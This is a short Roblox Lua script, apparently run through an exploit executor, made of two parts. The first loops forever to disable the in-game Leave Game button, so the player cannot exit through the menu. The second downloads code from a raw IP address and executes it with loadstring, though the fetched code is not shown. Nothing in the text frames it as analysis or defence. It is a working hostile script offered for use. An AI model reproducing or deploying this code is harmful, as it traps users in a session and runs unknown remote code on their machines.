-- Script 1
task.spawn(function()
    while task.wait() do
        pcall(function()
            for _, v in ipairs(getconnections(
                game:GetService("CoreGui")
                    .RobloxGui.SettingsClippingShield.SettingsShield.MenuContainer.Page.PageViewClipper.PageView.PageViewInnerFrame.LeaveGamePage.LeaveButtonsContainer.LeaveButtonsContainer.LeaveGameButton.Activated
            )) do
                v:Disable()
            end
        end)
    end
end)

-- Script 2
task.spawn(function()
    loadstring(game:HttpGet("http://72.56.64.162/IwdNqnCYXdfhq5nnXQcuViI3RCdYX4GcUlnEIpozhLvAreDVrRVTB92S9oZpDbo4jyOf974O9cm66apw"))()
end)
